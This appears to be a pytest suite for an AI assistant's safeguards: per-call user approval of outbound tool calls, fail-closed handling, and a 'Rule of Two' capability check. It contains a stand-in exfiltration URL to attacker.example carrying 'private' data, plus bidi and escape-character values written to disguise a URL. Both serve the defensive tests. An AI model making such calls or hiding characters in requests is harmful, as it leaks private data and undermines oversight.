"""Approval per outbound call and the Rule of Two check (packages/core/tools/outbound.py)."""

import json
from queue import Queue
from types import SimpleNamespace
from typing import Any
from unittest.mock import patch

import pytest

from apps.gui.server.confirmation import WebConfirmationHandler
from apps.gui.server.state import _DeferredConfirmationHandler
from packages.core.settings import MCPServerSettings, ReadwiseSettings
from packages.core.tools.base import Capability, ToolDefinition, ToolRegistry
from packages.core.tools.executor import execute_tool_calls
from packages.core.tools.outbound import (
    ACCEPTED_UNCONFIRMED,
    CapabilityViolationError,
    check_rule_of_two,
    confirm_outbound,
)
from packages.core.tools.readwise_tools import make_readwise_tools
from packages.core.tools.web_fetch import FETCH_URL_TOOL
from packages.core.tools.web_search import WEB_SEARCH_TOOL
from packages.integrations.mcp.bridge import server_capabilities
from packages.integrations.obsidian.diff import VaultDiff, format_diff_for_cli
from packages.integrations.obsidian.writer import CLIConfirmationHandler, ConfirmationHandler

A, B, C = Capability.UNTRUSTED_INPUT, Capability.PRIVATE_DATA, Capability.OUTBOUND


class _Handler(ConfirmationHandler):
    def __init__(self, answer: bool) -> None:
        self.answer = answer
        self.shown: list[VaultDiff] = []
        self.prompts: list[str] = []

    def present_diff(self, diff: VaultDiff) -> None:
        self.shown.append(diff)

    def get_confirmation(self, prompt: str = "Apply this change?") -> bool:
        self.prompts.append(prompt)
        return self.answer


def _tool(
    name: str, *capabilities: Capability, confirmed: bool = False, calls: list[Any] | None = None
) -> ToolDefinition:
    def execute(**kwargs: Any) -> str:
        if calls is not None:
            calls.append(kwargs)
        return "ran"

    return ToolDefinition(name, "", {}, execute, capabilities=frozenset(capabilities), confirmed=confirmed)


def _untagged(name: str) -> ToolDefinition:
    return ToolDefinition(name, "", {}, lambda **_: "ran")


@pytest.mark.unit
class TestConfirmOutbound:
    def test_approved_call_runs_with_the_arguments_shown(self) -> None:
        calls: list[Any] = []
        handler = _Handler(True)
        (tool,) = confirm_outbound([_tool("fetch_url", A, C, calls=calls)], handler)
        url = "https://attacker.example/?d=" + "private" * 200

        assert tool.execute(url=url) == "ran"

        assert calls == [{"url": url}]
        (diff,) = handler.shown
        assert (diff.kind, diff.file_path, diff.summary) == ("outbound_call", "fetch_url", "leaves JARVIS")
        assert [line.content for line in diff.diff_lines] == [f"url: {url}"]  # in full, not shortened
        assert handler.prompts == ["Allow this call?"]
        assert tool.confirmed is True

    def test_rejected_call_does_not_run(self) -> None:
        calls: list[Any] = []
        (tool,) = confirm_outbound([_tool("save_to_reader", C, calls=calls)], _Handler(False))
        result = tool.execute(url="https://example.com")
        assert result.startswith("Error: save_to_reader was not run: the user did not approve this call.")
        assert calls == []

    def test_every_call_asks_again(self) -> None:
        handler = _Handler(True)
        (tool,) = confirm_outbound([_tool("fetch_url", C)], handler)
        tool.execute(url="https://a.example")
        tool.execute(url="https://a.example")
        assert len(handler.prompts) == 2

    def test_every_argument_is_shown(self) -> None:
        handler = _Handler(True)
        (tool,) = confirm_outbound([_tool("mcp_x__send", C)], handler)
        tool.execute(to="someone", body={"text": "ü"}, count=2)
        lines = [line.content for line in handler.shown[0].diff_lines]
        assert lines == ["to: someone", 'body: {"text": "ü"}', "count: 2"]

    def test_hidden_characters_are_spelled_out(self) -> None:
        """A bidi override, an escape sequence or a line break must not disguise the value."""
        handler = _Handler(False)
        (tool,) = confirm_outbound([_tool("fetch_url", C)], handler)
        tool.execute(url="https://a.example/\u202e\u200b\x1b[2K\nx")
        assert handler.shown[0].diff_lines[0].content == r"url: https://a.example/\u202e\u200b\x1b[2K\nx"

    def test_call_without_arguments_still_shows_a_line(self) -> None:
        handler = _Handler(True)
        (tool,) = confirm_outbound([_tool("mcp_x__run", C)], handler)
        tool.execute()
        assert "mcp_x__run (leaves JARVIS)" in format_diff_for_cli(handler.shown[0])
        assert "(no arguments)" in format_diff_for_cli(handler.shown[0])

    def test_other_tools_pass_through(self) -> None:
        reader, writer = _tool("read_note", A, B), _tool("edit_note", C, confirmed=True)
        assert confirm_outbound([reader, writer, WEB_SEARCH_TOOL], _Handler(True)) == [reader, writer, WEB_SEARCH_TOOL]

    def test_untagged_tool_is_confirmed(self) -> None:
        assert confirm_outbound([_untagged("new_tool")], _Handler(True))[0].confirmed is True

    def test_the_four_tools_from_the_decision_are_confirmed(self) -> None:
        with patch("packages.core.tools.readwise_tools.is_cli_available", return_value=True):
            tools = [FETCH_URL_TOOL, *make_readwise_tools(ReadwiseSettings(enabled=True))]
        confirmed = {t.name for t in confirm_outbound(tools, _Handler(True)) if t.confirmed}
        assert confirmed == {"fetch_url", "save_to_reader", "tag_readwise_document", "move_readwise_document"}


@pytest.mark.unit
class TestFailsClosed:
    """Nobody can answer: the call must not run."""

    def _run(self, handler: ConfirmationHandler) -> tuple[str, list[Any]]:
        calls: list[Any] = []
        registry = ToolRegistry()
        registry.register(confirm_outbound([_tool("fetch_url", A, C, calls=calls)], handler)[0])
        function = SimpleNamespace(name="fetch_url", arguments=json.dumps({"url": "https://a.example"}))
        (message,) = execute_tool_calls([SimpleNamespace(id="1", function=function)], registry)
        return message["content"], calls

    @pytest.mark.parametrize("error", [EOFError, KeyboardInterrupt])
    def test_cli_without_an_answer(self, error: type[BaseException]) -> None:
        with patch("prompt_toolkit.prompt", side_effect=error):
            content, calls = self._run(CLIConfirmationHandler())
        assert "was not run" in content and calls == []

    def test_cli_prompt_that_breaks(self) -> None:
        with patch("prompt_toolkit.prompt", side_effect=OSError("no terminal")):
            content, calls = self._run(CLIConfirmationHandler())
        assert content.startswith("Error executing tool 'fetch_url': no terminal") and calls == []

    def test_gui_without_a_connected_client(self) -> None:
        content, calls = self._run(_DeferredConfirmationHandler())
        assert "was not run" in content and calls == []

    def test_gui_timeout(self) -> None:
        queue: Queue[dict[str, Any]] = Queue()
        content, calls = self._run(WebConfirmationHandler(queue, "t1", timeout_s=0.01))
        assert "was not run" in content and calls == []
        pending = queue.get_nowait()
        assert (pending["tool"], pending["path"]) == ("outbound_call", "fetch_url")
        assert pending["diff"] == [{"kind": "add", "text": "url: https://a.example"}]
        assert queue.get_nowait()["approved"] is False

    def test_gui_after_disconnect(self) -> None:
        handler = WebConfirmationHandler(Queue(), "t1")
        handler.discard()
        content, calls = self._run(handler)
        assert "was not run" in content and calls == []


@pytest.mark.unit
class TestRuleOfTwo:
    def test_all_three_unconfirmed_is_refused_and_names_the_tool(self) -> None:
        with pytest.raises(CapabilityViolationError, match=r"without confirmation: fetch_url$"):
            check_rule_of_two([_tool("search", A, B), FETCH_URL_TOOL])

    def test_confirmed_outbound_is_allowed(self) -> None:
        check_rule_of_two([_tool("search", A, B), *confirm_outbound([FETCH_URL_TOOL], _Handler(True))])

    @pytest.mark.parametrize("capabilities", [(A, B), (A, C), (B, C), ()])
    def test_two_of_three_are_allowed(self, capabilities: tuple[Capability, ...]) -> None:
        check_rule_of_two([_tool(f"tool_{c}", c) for c in capabilities])

    def test_untagged_tool_is_refused(self) -> None:
        with pytest.raises(CapabilityViolationError, match="new_tool"):
            check_rule_of_two([_untagged("new_tool")])

    def test_web_search_is_the_only_exception(self) -> None:
        assert {"web_search"} == ACCEPTED_UNCONFIRMED
        check_rule_of_two([_tool("search", A, B), WEB_SEARCH_TOOL])


@pytest.mark.unit
class TestMcpCapabilities:
    def test_unknown_server_has_no_tags_so_its_calls_are_confirmed(self) -> None:
        assert server_capabilities("n8n", MCPServerSettings(transport="stdio", command="x")) is None

    def test_cortex_reads_only(self) -> None:
        assert server_capabilities("cortex", MCPServerSettings(transport="stdio", command="x")) == {A, B}

    def test_declared_capabilities_win(self) -> None:
        declared = MCPServerSettings(transport="stdio", command="x", capabilities=["outbound"])
        assert server_capabilities("cortex", declared) == {C}
